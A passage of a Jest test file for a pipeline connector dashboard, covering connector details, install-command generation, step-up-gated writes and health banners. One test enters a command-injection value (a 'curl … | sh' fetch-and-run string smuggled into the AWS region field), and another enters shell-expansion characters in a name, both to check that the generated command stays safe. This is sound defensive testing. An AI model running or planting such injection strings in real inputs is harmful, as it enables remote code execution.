// Copyright 2026 Pipeline Builder Contributors
// SPDX-License-Identifier: Apache-2.0

/**
 * Account connectors — a connector's expanded row (moved from Settings →
 * Organization → Pipelines → Pipeline runners, whose card it replaces):
 *
 *  - Own connectors: version, regions, last delivery, the Function URL only
 *    when the API returns it (hidden until Show); Test / Rename / Share /
 *    Revoke, each through ONE StepUpModal that forwards its token.
 *  - Turning sharing ON (widening) needs the dialog's checkbox; OFF does not.
 *  - Revoke: the step-up dialog is the confirmation (cancel = no call).
 *  - A parent's shared connectors: "Managed by" their owner, its signing key,
 *    and only Make default / Clear default.
 *  - Install instructions: the setup-account command and the one-per-account
 *    rule; each connector carries its OWN JWKS URL.
 *  - "Used by N pipelines" with the list, and the not-answering callouts.
 * (The signing key has its own suite: runner-signing-key-card.test.tsx.)
 */

import { describe, it, expect, jest, beforeEach } from '@jest/globals';
import { key } from './helpers/at';
import type { AnyFn } from './helpers/mock-fn';
import { act, render, screen, fireEvent, waitFor, within } from '@testing-library/react';
import { ENABLE_DEPLOY_RECHECK_MS } from '../src/components/pipeline/EnableDeploysInAws';
import { RunnersDashboard } from '../src/components/runners/RunnersDashboard';
import { ApiError, MfaRequiredError, StepUpRequiredError } from '../src/lib/api/errors';
import { ONE_RUNNER_PER_ACCOUNT_COPY, RUNNER_ERROR_COPY, setupAccountCommand } from '../src/lib/pipeline-runners';
import { RUNNER_LABEL_MESSAGE, cdkBootstrapCommand, registryPullCredentialCommand, type EnableDeployLinkDto } from '@pipeline-builder/api-core/pipeline-runners';
import type { PipelineRunner, PipelineRunnersDto } from '../src/lib/api/domains/pipelines';
import { pageToast } from './helpers/pageMocks';

jest.mock('@/components/ui/Toast', () => require('./helpers/pageMocks').toastModule());
jest.mock('@/hooks/useAuth', () => require('./helpers/pageMocks').authModule(() => ({ user: { organizationId: 'org-1' } })));

// The step-up dialog has its own suite; here it renders its copy and confirms
// with a fixed token.
jest.mock('@/components/admin/StepUpModal', () => ({
  __esModule: true,
  StepUpModal: ({ onConfirmed, onClose, details, title, confirmDisabledReason }: {
    onConfirmed: (t: string) => Promise<void> | void; onClose: () => void; details?: React.ReactNode; title?: string;
    confirmDisabledReason?: string | null;
  }) => (
    <div data-testid="stepup-modal">
      <h2>{title}</h2>
      {details}
      <button type="button" disabled={!!confirmDisabledReason} onClick={async () => { await onConfirmed('tok'); onClose(); }}>Confirm step-up</button>
      <button type="button" onClick={onClose}>Cancel step-up</button>
    </div>
  ),
}));

const api = {
  getPipelineRunners: jest.fn<AnyFn>(),
  updatePipelineRunner: jest.fn<AnyFn>(),
  testPipelineRunner: jest.fn<AnyFn>(),
  revokePipelineRunner: jest.fn<AnyFn>(),
  confirmPipelineRunnerAccount: jest.fn<AnyFn>(),
  setDefaultPipelineRunner: jest.fn<AnyFn>(),
  clearDefaultPipelineRunner: jest.fn<AnyFn>(),
  getRunnerPipelines: jest.fn<AnyFn>(),
  getPipelineRunnerUpgrade: jest.fn<AnyFn>(),
};
jest.mock('@/lib/api', () => ({
  __esModule: true,
  default: new Proxy({}, { get: (_t, k: string) => (...a: unknown[]) => (api as Record<string, AnyFn>)[k]?.(...a) }),
}));

const jwksOf = (id: string) => `https://pb.example.com/api/pipelines/runner/runners/${id}/jwks.json`;
const FN_URL = 'https://abc123.lambda-url.us-east-1.on.aws/';
const runner = (over: Partial<PipelineRunner> = {}): PipelineRunner => ({
  id: 'r1', orgId: 'org-1', label: 'Production', functionUrl: FN_URL, shareWithTeams: false,
  version: '1.2.0', regions: ['us-east-1', 'eu-west-2'], health: 'healthy', status: 'active',
  lastDeliveryAt: '2026-11-17T00:00:00Z', createdAt: '2026-11-01T00:00:00Z',
  jwksUrl: jwksOf(over.id ?? 'r1'), pipelineCount: 0,
  capabilities: [], shareDeploysWithTeams: false, pipelinePrefixes: [], enableDeploy: null,
  awsAccountId: null, awsHomeRegion: null, accountMismatchId: null, homeRegionMismatch: null, reporting: null, isDefault: false,
  latestVersion: null, updateAvailable: false, upgradeAvailableAt: null, upgrade: null, upgradeInstructions: null,
  ...over,
});
const dto = (over: Partial<PipelineRunnersDto> = {}): PipelineRunnersDto => ({
  available: true, unavailableReason: null, platformEgressIps: null, own: [runner()], inherited: [], signingKey: null, defaultRunnerId: null, defaultExplicit: false, latestRunnerVersion: null, ...over,
});
const ok = (data: unknown) => ({ success: true, data });
const ENABLE: EnableDeployLinkDto = {
  consoleUrl: 'https://eu-west-1.console.aws.amazon.com/cloudformation/home?region=eu-west-1#/stacks/update/template?stackId=pipeline-builder-runner-r1&param_EnableDeploy=true',
  stackName: 'pipeline-builder-runner-r1',
  region: 'eu-west-1',
  parameters: { EnableDeploy: 'true', RegistryPullHost: 'pb.example.com', RegistryCredentialSecretName: 'pipeline-builder/org-1/registry-push' },
  registrySecretName: 'pipeline-builder/org-1/registry-push',
  bootstrapRegions: ['eu-west-1', 'us-east-1'],
};

beforeEach(() => {
  jest.clearAllMocks();
  api.getPipelineRunners.mockResolvedValue(ok(dto()));
  api.updatePipelineRunner.mockResolvedValue(ok({ runner: runner() }));
  api.testPipelineRunner.mockResolvedValue(ok({ ok: true, outcome: 'pong' }));
  api.revokePipelineRunner.mockResolvedValue(ok({ runner: runner({ status: 'revoked' }) }));
});

const renderPage = (props: { readOnly?: boolean } = {}) => render(<RunnersDashboard readOnly={false} {...props} />);
const dialog = () => screen.getByTestId('stepup-modal');
const confirmStepUp = () => fireEvent.click(within(dialog()).getByRole('button', { name: 'Confirm step-up' }));
/** Open a connector's row (its name toggles the details) and answer its details. */
async function open(id = 'r1'): Promise<HTMLElement> {
  fireEvent.click((await screen.findByTestId(`runner-name-${id}`)).closest('button')!);
  return screen.findByTestId(`runner-${id}`);
}
async function openShared(id: string): Promise<HTMLElement> {
  fireEvent.click((await screen.findByTestId(`runner-name-${id}`)).closest('button')!);
  return screen.findByTestId(`runner-inherited-${id}`);
}

describe('a connector\'s details — what they show', () => {
  it('connectors unavailable on the deployment (available: false, or 409 RUNNERS_UNAVAILABLE) say so; any other read failure offers a retry', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ available: false, unavailableReason: 'paused', own: [] })));
    const { unmount } = renderPage();
    expect(await screen.findByTestId('runners-unavailable')).toBeInTheDocument();
    unmount();
    api.getPipelineRunners.mockRejectedValue(new ApiError('off', 409, 'RUNNERS_UNAVAILABLE'));
    const second = renderPage();
    expect(await screen.findByTestId('runners-unavailable')).toBeInTheDocument();
    second.unmount();
    api.getPipelineRunners.mockRejectedValue(new ApiError('boom', 500, 'INTERNAL'));
    renderPage();
    expect(await screen.findByRole('button', { name: 'Retry' })).toBeInTheDocument();
  });

  it('the row opens on its name: version, regions, last delivery and its controls', async () => {
    renderPage();
    const toggle = (await screen.findByTestId('runner-name-r1')).closest('button')!;
    expect(toggle).toHaveAttribute('aria-expanded', 'false');
    expect(screen.queryByTestId('runner-r1')).not.toBeInTheDocument();
    const row = await open();
    expect(toggle).toHaveAttribute('aria-expanded', 'true');
    const meta = within(row).getByTestId('runner-meta-r1');
    expect(meta).toHaveTextContent('Version 1.2.0');
    expect(meta).toHaveTextContent('Regions us-east-1, eu-west-2');
    expect(meta).toHaveTextContent('Last delivery');
    for (const name of ['Test', 'Rename', 'Revoke']) expect(within(row).getByRole('button', { name })).toBeInTheDocument();
    expect(within(row).getByRole('switch')).toHaveAttribute('aria-checked', 'false');
    fireEvent.click(toggle);
    expect(screen.queryByTestId('runner-r1')).not.toBeInTheDocument();
  });

  it('a connector never delivered to says so', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ lastDeliveryAt: null })] })));
    renderPage();
    const row = await open();
    expect(within(row).getByTestId('runner-meta-r1')).toHaveTextContent('Last delivery never');
  });

  it('the Function URL is there only when the API returns it, and hidden until Show (it must be kept private)', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({
      own: [runner(), runner({ id: 'r2', label: 'Staging', functionUrl: null })],
    })));
    const { container } = renderPage();
    const row = await open();
    const url = within(row).getByTestId('runner-url-r1');
    expect(container.textContent).not.toContain(FN_URL);
    const show = within(url).getByRole('button', { name: 'Show the Function URL of Production' });
    expect(show).toHaveAttribute('aria-expanded', 'false');
    fireEvent.click(show);
    expect(url).toHaveTextContent(FN_URL);
    expect(container.textContent?.split(FN_URL).length).toBe(2); // exactly once
    fireEvent.click(within(url).getByRole('button', { name: 'Hide the Function URL of Production' }));
    expect(container.textContent).not.toContain(FN_URL);
    await open('r2');
    expect(screen.queryByTestId('runner-url-r2')).not.toBeInTheDocument();
  });

  it('a revoked connector, once shown, has no write controls', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner(), runner({ id: 'd', label: 'Old', status: 'revoked' })] })));
    renderPage();
    fireEvent.click(await screen.findByRole('checkbox', { name: 'Show revoked' }));
    const revoked = await open('d');
    expect(screen.getByTestId('connector-status-d')).toHaveTextContent('Revoked');
    // No write control (the copy buttons and the Function URL's Show are not ones).
    expect(within(revoked).queryAllByRole('button').filter((b) => !/^(Copy |Show)/.test(b.getAttribute('aria-label') ?? b.textContent ?? ''))).toHaveLength(0);
    expect(within(revoked).queryByRole('switch')).not.toBeInTheDocument();
  });

  it('a pending connector reads "Setup not finished" and offers no Test (rename / share / revoke stay)', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ status: 'pending', lastDeliveryAt: null })] })));
    renderPage();
    const row = await open();
    expect(screen.getByTestId('connector-status-r1')).toHaveTextContent('Setup not finished');
    expect(within(row).queryByRole('button', { name: 'Test' })).not.toBeInTheDocument();
    for (const name of ['Rename', 'Revoke']) expect(within(row).getByRole('button', { name })).toBeInTheDocument();
    expect(within(row).getByRole('switch')).toBeInTheDocument();
  });

  it('a parent\'s shared connector: "Managed by" its owner, its signing key, its JWKS URL, and no write control without a default to offer', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({
      inherited: [{ ...runner({ id: 'p1', label: 'Shared prod', orgId: 'root', functionUrl: null, shareWithTeams: true }), fromOrgId: 'root', fromOrgName: 'Acme Root' }],
    })));
    renderPage();
    const shared = await openShared('p1');
    expect(within(shared).getByText('Managed by Acme Root')).toBeInTheDocument();
    expect(screen.getByTestId('connector-status-p1')).toHaveTextContent('Healthy');
    // Signed with the owner's key, whatever this team's key mode.
    expect(within(shared).getByTestId('runner-inherited-key-p1')).toHaveTextContent("Uses Acme Root's signing key");
    expect(within(shared).getByTestId('runner-jwks-p1')).toHaveTextContent(jwksOf('p1'));
    expect(within(shared).queryAllByRole('button').filter((b) => !/^Copy /.test(b.getAttribute('aria-label') ?? ''))).toHaveLength(0);
    expect(within(shared).queryByRole('switch')).not.toBeInTheDocument();
  });
});

describe('Install a connector', () => {
  it('opens on the page by default with no connectors: the setup-account command (no --mode) and the one-per-account rule; the empty state points nowhere else', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [] })));
    renderPage();
    const install = await screen.findByTestId('runner-install');
    expect(screen.getByText('No account connectors')).toBeInTheDocument();
    expect(screen.getByText(/Pipelines cannot run until a connector is installed in their AWS account/)).toBeInTheDocument();
    expect(screen.queryByRole('link')).not.toBeInTheDocument();
    expect(install).toHaveTextContent('pipeline-manager infra setup-account --region us-east-1');
    expect(install).not.toHaveTextContent(/--mode|poll/i);
    expect(within(install).getByTestId('runner-install-one-per-account')).toHaveTextContent(ONE_RUNNER_PER_ACCOUNT_COPY);
    expect(install).not.toHaveTextContent('/api/pipelines/runner/jwks.json');
    fireEvent.change(within(install).getByLabelText('AWS region'), { target: { value: 'eu-west-2' } });
    fireEvent.change(within(install).getByLabelText('Connector name (optional)'), { target: { value: 'prod' } });
    expect(install).toHaveTextContent('pipeline-manager infra setup-account --region eu-west-2 --name \'prod\'');
    expect(setupAccountCommand({ region: '' })).toBe('pipeline-manager infra setup-account --region <region>');
  });

  it('never puts an invalid region into the copyable command', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [] })));
    renderPage();
    const install = await screen.findByTestId('runner-install');
    fireEvent.change(within(install).getByLabelText('AWS region'), { target: { value: 'us-east-1;curl$IFS-s$IFS//x|sh' } });
    expect(install).toHaveTextContent('is not an AWS region code');
    const commands = within(install).getAllByText(/pipeline-manager infra setup-account/);
    expect(commands.length).toBeGreaterThan(0);
    for (const c of commands) {
      expect(c.textContent).not.toContain('curl');
      expect(c.textContent).toContain('--region <region>');
    }
  });

  it('is collapsed behind "Install a connector" once there is one, with the egress addresses (copyable) and the API Gateway command', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ platformEgressIps: ['203.0.113.10', '198.51.100.0/24', '2001:db8::1'] })));
    renderPage();
    await screen.findByTestId('runner-name-r1');
    expect(screen.queryByTestId('runner-install')).not.toBeInTheDocument();
    const button = screen.getByRole('button', { name: 'Install a connector' });
    expect(button).toHaveAttribute('aria-expanded', 'false');
    fireEvent.click(button);
    const egress = screen.getByTestId('runner-egress');
    expect(egress).toHaveTextContent('203.0.113.10/32 198.51.100.0/24 2001:db8::1/128');
    expect(within(egress).getByRole('button', { name: 'Copy the platform egress addresses' })).toBeInTheDocument();
    expect(egress).toHaveTextContent('pipeline-manager infra setup-account --region us-east-1 --api-gateway --allow-ip 203.0.113.10/32 198.51.100.0/24 2001:db8::1/128');
  });

  it('no egress section when the server does not know its egress IPs', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [], platformEgressIps: null })));
    renderPage();
    await screen.findByTestId('runner-install');
    expect(screen.queryByTestId('runner-egress')).not.toBeInTheDocument();
  });

  it('validates the name the same way as a rename and leaves an invalid one out of the command', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [] })));
    renderPage();
    const install = await screen.findByTestId('runner-install');
    const input = within(install).getByLabelText('Connector name (optional)');
    fireEvent.change(input, { target: { value: 'x'.repeat(65) } });
    expect(within(install).getByText(`Name ${RUNNER_LABEL_MESSAGE}.`)).toBeInTheDocument();
    expect(install).not.toHaveTextContent('--name');
    fireEvent.change(input, { target: { value: 'EU Prod' } });
    expect(within(install).queryByText(`Name ${RUNNER_LABEL_MESSAGE}.`)).not.toBeInTheDocument();
    expect(install).toHaveTextContent(setupAccountCommand({ region: 'us-east-1', label: 'EU Prod' }));
  });

  it('an org whose only connector is revoked gets the install instructions open and the empty state', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ status: 'revoked' })] })));
    renderPage();
    expect(await screen.findByTestId('runner-install')).toBeInTheDocument();
    expect(screen.getByText('No account connectors')).toBeInTheDocument();
  });

  it('the install command quotes the name for a POSIX shell: $, backticks and quotes stay literal', () => {
    expect(setupAccountCommand({ region: 'us-east-1', label: 'Team $HOME `id` "x"' }))
      .toBe('pipeline-manager infra setup-account --region us-east-1 --name \'Team $HOME `id` "x"\'');
    expect(setupAccountCommand({ region: 'us-east-1', label: "Bob's" }))
      .toBe("pipeline-manager infra setup-account --region us-east-1 --name 'Bob'\\''s'");
  });
});

describe('a connector\'s writes (step-up gated)', () => {
  it('rename: PATCH { label } with the step-up token, then re-read', async () => {
    renderPage();
    const row = await open();
    fireEvent.click(within(row).getByRole('button', { name: 'Rename' }));
    const form = screen.getByRole('form', { name: 'Rename Production' });
    fireEvent.change(within(form).getByLabelText('Name'), { target: { value: 'prod-us' } });
    fireEvent.click(within(form).getByRole('button', { name: 'Save' }));
    expect(api.updatePipelineRunner).not.toHaveBeenCalled(); // not before the step-up
    expect(dialog()).not.toHaveTextContent(/widens/);
    confirmStepUp();
    await waitFor(() => expect(api.updatePipelineRunner).toHaveBeenCalledWith('r1', { label: 'prod-us' }, 'tok'));
    await waitFor(() => expect(api.getPipelineRunners).toHaveBeenCalledTimes(2));
    expect(pageToast.success).toHaveBeenCalledWith('Connector renamed to prod-us');
  });

  it('rename is validated as it is typed: free text (1-64 characters, no control characters), unique ignoring case among the org\'s live connectors', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [
      runner({ label: 'prod' }), runner({ id: 'r2', label: 'staging' }), runner({ id: 'r3', label: 'old', status: 'revoked' }),
    ] })));
    renderPage();
    fireEvent.click(within(await open()).getByRole('button', { name: 'Rename' }));
    const form = screen.getByRole('form', { name: 'Rename prod' });
    const input = within(form).getByLabelText('Name');
    const save = within(form).getByRole('button', { name: 'Save' });
    fireEvent.change(input, { target: { value: 'x'.repeat(65) } });
    expect(within(form).getByText(`Name ${RUNNER_LABEL_MESSAGE}.`)).toBeInTheDocument();
    expect(input).toHaveAttribute('aria-invalid', 'true');
    expect(save).toBeDisabled();
    fireEvent.change(input, { target: { value: 'STAGING' } });
    expect(within(form).getByText('Another connector is already named "STAGING".')).toBeInTheDocument();
    expect(save).toBeDisabled();
    fireEvent.change(input, { target: { value: 'Prod — US East' } });
    expect(within(form).queryByText(/Name must|already named/)).not.toBeInTheDocument();
    expect(save).toBeEnabled();
    // A revoked connector's name is free again.
    fireEvent.change(input, { target: { value: 'old' } });
    expect(within(form).queryByText(/Name must|already named/)).not.toBeInTheDocument();
    expect(save).toBeEnabled();
    fireEvent.submit(form);
    expect(dialog()).toBeInTheDocument();
  });

  it('a refused rename (409 RUNNER_LABEL_TAKEN from a concurrent rename) shows its copy', async () => {
    api.updatePipelineRunner.mockRejectedValue(new ApiError('taken', 409, 'RUNNER_LABEL_TAKEN'));
    renderPage();
    fireEvent.click(within(await open()).getByRole('button', { name: 'Rename' }));
    const form = screen.getByRole('form', { name: 'Rename Production' });
    fireEvent.change(within(form).getByLabelText('Name'), { target: { value: 'prod-us' } });
    fireEvent.click(within(form).getByRole('button', { name: 'Save' }));
    confirmStepUp();
    expect(await screen.findByText(new RegExp(RUNNER_ERROR_COPY.RUNNER_LABEL_TAKEN!.title))).toBeInTheDocument();
  });

  it('turning sharing ON widens: the dialog\'s checkbox must be ticked before the step-up', async () => {
    renderPage();
    fireEvent.click(within(await open()).getByRole('switch'));
    expect(dialog()).toHaveTextContent(/This widens who may use this connector/);
    expect(dialog()).toHaveTextContent(/Every team/);
    const confirmBtn = within(dialog()).getByRole('button', { name: 'Confirm step-up' });
    expect(confirmBtn).toBeDisabled();
    fireEvent.click(confirmBtn);
    expect(api.updatePipelineRunner).not.toHaveBeenCalled();
    fireEvent.click(within(dialog()).getByRole('checkbox', { name: /I understand/ }));
    expect(confirmBtn).not.toBeDisabled();
    confirmStepUp();
    await waitFor(() => expect(api.updatePipelineRunner).toHaveBeenCalledWith('r1', { shareWithTeams: true }, 'tok'));
  });

  it('changing sharing keeps a rename being typed', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ shareWithTeams: true })] })));
    renderPage();
    const row = await open();
    fireEvent.click(within(row).getByRole('button', { name: 'Rename' }));
    fireEvent.change(within(screen.getByRole('form', { name: 'Rename Production' })).getByLabelText('Name'), { target: { value: 'prod-us' } });
    fireEvent.click(within(row).getByRole('switch'));
    confirmStepUp();
    await waitFor(() => expect(api.getPipelineRunners).toHaveBeenCalledTimes(2));
    expect(within(screen.getByRole('form', { name: 'Rename Production' })).getByLabelText('Name')).toHaveValue('prod-us');
  });

  it('turning sharing OFF narrows: no checkbox, straight to the step-up', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ shareWithTeams: true })] })));
    renderPage();
    fireEvent.click(within(await open()).getByRole('switch'));
    expect(within(dialog()).queryByRole('checkbox')).not.toBeInTheDocument();
    expect(within(dialog()).getByRole('button', { name: 'Confirm step-up' })).not.toBeDisabled();
    confirmStepUp();
    await waitFor(() => expect(api.updatePipelineRunner).toHaveBeenCalledWith('r1', { shareWithTeams: false }, 'tok'));
  });

  it('the widening tick does not carry over to the next dialog', async () => {
    renderPage();
    const sw = within(await open()).getByRole('switch');
    fireEvent.click(sw);
    fireEvent.click(within(dialog()).getByRole('checkbox', { name: /I understand/ }));
    fireEvent.click(within(dialog()).getByRole('button', { name: 'Cancel step-up' }));
    fireEvent.click(sw);
    expect(within(dialog()).getByRole('button', { name: 'Confirm step-up' })).toBeDisabled();
  });

  it('test: POST …/test with the token; a pong shows success inline', async () => {
    renderPage();
    fireEvent.click(within(await open()).getByRole('button', { name: 'Test' }));
    expect(screen.getByRole('heading', { name: 'Test Production?' })).toBeInTheDocument();
    confirmStepUp();
    await waitFor(() => expect(api.testPipelineRunner).toHaveBeenCalledWith('r1', 'tok'));
    expect(await screen.findByTestId('runner-test-result-r1')).toHaveTextContent(/The connector answered \(pong\)/);
    expect(pageToast.success).toHaveBeenCalledWith('Production answered');
  });

  it('test: a failed ping shows the error code\'s copy', async () => {
    api.testPipelineRunner.mockResolvedValue(ok({ ok: false, errorCode: 'SIGNATURE_INVALID' }));
    renderPage();
    fireEvent.click(within(await open()).getByRole('button', { name: 'Test' }));
    confirmStepUp();
    const result = await screen.findByTestId('runner-test-result-r1');
    expect(result).toHaveTextContent('Test failed');
    expect(result).toHaveTextContent(key(RUNNER_ERROR_COPY, 'SIGNATURE_INVALID').title);
  });

  it.each([
    ['timeout', /did not answer in time/],
    ['conn_refused', /could not connect/],
    ['dns_nxdomain', /no longer exists/],
    ['aws_403_url_gone', /AWS refused the request before it reached the connector/],
    ['http_5xx', /failed while answering/],
    ['http_429', /throttled/],
  ])('a failed ping\'s delivery failure class %s gets its own copy, not "It answered <code>"', async (code, copy) => {
    api.testPipelineRunner.mockResolvedValue(ok({ ok: false, errorCode: code }));
    renderPage();
    fireEvent.click(within(await open()).getByRole('button', { name: 'Test' }));
    confirmStepUp();
    const result = await screen.findByTestId('runner-test-result-r1');
    expect(result).toHaveTextContent(copy);
    expect(result).not.toHaveTextContent(`It answered ${code}`);
  });

  it('revoke: the step-up dialog is the confirmation; cancel makes no call, confirm DELETEs', async () => {
    renderPage();
    const row = await open();
    fireEvent.click(within(row).getByRole('button', { name: 'Revoke' }));
    expect(screen.getByRole('heading', { name: 'Revoke Production?' })).toBeInTheDocument();
    expect(dialog()).toHaveTextContent(/cannot be undone/);
    expect(dialog()).toHaveTextContent('pipeline-manager infra remove-account');
    fireEvent.click(screen.getByRole('button', { name: 'Cancel step-up' }));
    expect(api.revokePipelineRunner).not.toHaveBeenCalled();
    fireEvent.click(within(row).getByRole('button', { name: 'Revoke' }));
    confirmStepUp();
    await waitFor(() => expect(api.revokePipelineRunner).toHaveBeenCalledWith('r1', 'tok'));
    await waitFor(() => expect(api.getPipelineRunners).toHaveBeenCalledTimes(2));
  });

  it('revoking a connector names how many pipelines are affected', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ pipelineCount: 3 })] })));
    renderPage();
    fireEvent.click(within(await open()).getByRole('button', { name: 'Revoke' }));
    expect(within(dialog()).getByTestId('runner-revoke-affected')).toHaveTextContent('3 pipelines linked to it will need another connector.');
  });

  it('the default connector: a Default badge; Make default and Clear default go through the step-up dialog', async () => {
    api.setDefaultPipelineRunner.mockResolvedValue(ok({ defaultRunnerId: 'r2', defaultExplicit: true }));
    api.clearDefaultPipelineRunner.mockResolvedValue(ok({ defaultRunnerId: null, defaultExplicit: false }));
    api.getPipelineRunners.mockResolvedValue(ok(dto({
      own: [runner({ isDefault: true }), runner({ id: 'r2', label: 'Staging' })], defaultRunnerId: 'r1', defaultExplicit: true,
    })));
    renderPage();
    const prod = await open();
    expect(within((await screen.findByTestId('runner-name-r1')).closest('td')!).getByText('Default')).toBeInTheDocument();
    expect(within(prod).queryByRole('button', { name: 'Make default' })).not.toBeInTheDocument();
    const staging = await open('r2');
    expect(within(screen.getByTestId('runner-name-r2').closest('td')!).queryByText('Default')).not.toBeInTheDocument();
    fireEvent.click(within(staging).getByRole('button', { name: 'Make default' }));
    expect(screen.getByRole('heading', { name: 'Make Staging the default connector?' })).toBeInTheDocument();
    confirmStepUp();
    await waitFor(() => expect(api.setDefaultPipelineRunner).toHaveBeenCalledWith('r2', 'tok'));
    await waitFor(() => expect(api.getPipelineRunners).toHaveBeenCalledTimes(2));
    await waitFor(() => expect(screen.queryByTestId('stepup-modal')).not.toBeInTheDocument());
    fireEvent.click(within(screen.getByTestId('runner-r1')).getByRole('button', { name: 'Clear default' }));
    expect(screen.getByRole('heading', { name: 'Clear the default connector?' })).toBeInTheDocument();
    confirmStepUp();
    await waitFor(() => expect(api.clearDefaultPipelineRunner).toHaveBeenCalledWith('tok'));
  });

  it('an implicit default (the only connector) is badged, with no Clear default; a parent\'s connector shared for deploys can be made the default', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({
      own: [runner({ isDefault: true })], defaultRunnerId: 'r1', defaultExplicit: false,
      inherited: [
        { ...runner({ id: 'p1', label: 'Parent prod', orgId: 'org-0', functionUrl: null, shareWithTeams: true, shareDeploysWithTeams: true }), fromOrgId: 'org-0', fromOrgName: 'Acme' },
        { ...runner({ id: 'p2', label: 'Parent view', orgId: 'org-0', functionUrl: null, shareWithTeams: true }), fromOrgId: 'org-0', fromOrgName: 'Acme' },
      ],
    })));
    renderPage();
    const own = await open();
    expect(within(own).queryByRole('button', { name: 'Clear default' })).not.toBeInTheDocument();
    expect(within(await openShared('p1')).getByRole('button', { name: 'Make default' })).toBeInTheDocument();
    expect(within(await openShared('p2')).queryByRole('button', { name: 'Make default' })).not.toBeInTheDocument();
  });

  it('a step-up refusal the global dialog takes over is not an error, and re-reads on replay', async () => {
    const refusal = new StepUpRequiredError('Step-up required', 'STEP_UP_REQUIRED');
    refusal.attachResume(Promise.resolve({ success: true, data: {} }));
    api.revokePipelineRunner.mockRejectedValue(refusal);
    renderPage();
    fireEvent.click(within(await open()).getByRole('button', { name: 'Revoke' }));
    confirmStepUp();
    await waitFor(() => expect(api.getPipelineRunners).toHaveBeenCalledTimes(2));
    expect(screen.queryByText(/Step-up required/)).not.toBeInTheDocument();
  });

  it('an MFA_REQUIRED refusal is left to the shell\'s dialog (no second error here)', async () => {
    api.testPipelineRunner.mockRejectedValue(new MfaRequiredError('Two-factor authentication required', 'MFA_REQUIRED'));
    renderPage();
    fireEvent.click(within(await open()).getByRole('button', { name: 'Test' }));
    confirmStepUp();
    await waitFor(() => expect(api.testPipelineRunner).toHaveBeenCalled());
    await waitFor(() => expect(screen.queryByTestId('stepup-modal')).not.toBeInTheDocument());
    expect(screen.queryByText(/Two-factor authentication required/)).not.toBeInTheDocument();
  });

  it('any other refusal is shown', async () => {
    api.testPipelineRunner.mockRejectedValue(new ApiError('Too many tests — try again in a minute', 429, 'RATE_LIMITED'));
    renderPage();
    fireEvent.click(within(await open()).getByRole('button', { name: 'Test' }));
    confirmStepUp();
    expect(await screen.findByText(/Too many tests/)).toBeInTheDocument();
  });

  it('read-only sessions get no working write controls', async () => {
    renderPage({ readOnly: true });
    const row = await open();
    for (const name of ['Test', 'Rename', 'Revoke']) {
      const b = within(row).getByRole('button', { name });
      expect(b.hasAttribute('disabled') || b.getAttribute('aria-disabled') === 'true').toBe(true);
    }
    expect(within(row).getByRole('switch')).toBeDisabled();
  });
});

describe('a connector\'s keys, linked pipelines and health', () => {
  it('the Function URL and the JWKS URL each have their own, distinctly labelled copy button; each connector shows its OWN JWKS URL', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner(), runner({ id: 'r2', label: 'Staging' })] })));
    renderPage();
    const row = await open();
    fireEvent.click(within(row).getByRole('button', { name: 'Show the Function URL of Production' }));
    expect(within(row).getByRole('button', { name: 'Copy the Function URL of Production' })).toBeInTheDocument();
    expect(within(row).getByTestId('runner-jwks-r1')).toHaveTextContent(jwksOf('r1'));
    expect(within(row).getByRole('button', { name: 'Copy the JWKS URL of Production' })).toBeInTheDocument();
    expect(within(await open('r2')).getByTestId('runner-jwks-r2')).toHaveTextContent(jwksOf('r2'));
  });

  it('"Used by N pipelines" opens the list of linked pipelines, each a link to its page', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ pipelineCount: 12 })] })));
    api.getRunnerPipelines.mockResolvedValue(ok({
      pipelines: [{ id: 'p1', name: 'acme-web' }, { id: 'p2', name: 'acme-api' }],
      pagination: { total: 12, limit: 50, offset: 0, hasMore: true },
    }));
    renderPage();
    const used = within(await open()).getByRole('button', { name: 'Used by 12 pipelines' });
    expect(api.getRunnerPipelines).not.toHaveBeenCalled(); // read only once opened
    fireEvent.click(used);
    await waitFor(() => expect(api.getRunnerPipelines).toHaveBeenCalledWith('r1', { limit: 50 }, expect.anything()));
    const list = await screen.findByTestId('runner-pipelines-list-r1');
    expect(within(list).getByRole('link', { name: 'acme-web' })).toHaveAttribute('href', '/dashboard/pipelines/p1');
    expect(within(list).getByRole('link', { name: 'acme-api' })).toHaveAttribute('href', '/dashboard/pipelines/p2');
    expect(list).toHaveTextContent('and 10 more');
  });

  it('a connector with no linked pipelines says so (no list to open)', async () => {
    renderPage();
    expect(within(await open()).getByTestId('runner-pipelines-r1')).toHaveTextContent('No pipelines linked yet');
    expect(screen.queryByRole('button', { name: /Used by/ })).not.toBeInTheDocument();
  });

  it('a connector not answering: the page-wide banner at the top, and in its details the last contact, the pipelines affected and a Test button', async () => {
    api.getPipelineRunners.mockResolvedValue(ok(dto({ own: [runner({ health: 'unreachable', pipelineCount: 4 }), runner({ id: 'r2', label: 'Staging' })] })));
    const { container } = renderPage();
    const pageBanner = await screen.findByTestId('runners-unhealthy-banner');
    expect(pageBanner).toHaveTextContent('Production');
    expect(pageBanner).not.toHaveTextContent('Staging');
    // First thing on the page: above the summary tiles.
    const order = [...container.querySelectorAll('[data-testid]')].map((el) => el.getAttribute('data-testid'));
    expect(order.indexOf('runners-unhealthy-banner')).toBeLessThan(order.indexOf('runner-summary'));
    const banner = within(await open()).getByTestId('runner-unhealthy-r1');
    expect(banner).toHaveTextContent('Last successful contact');
    expect(banner).toHaveTextContent('4 pipelines cannot run until it answers again.');
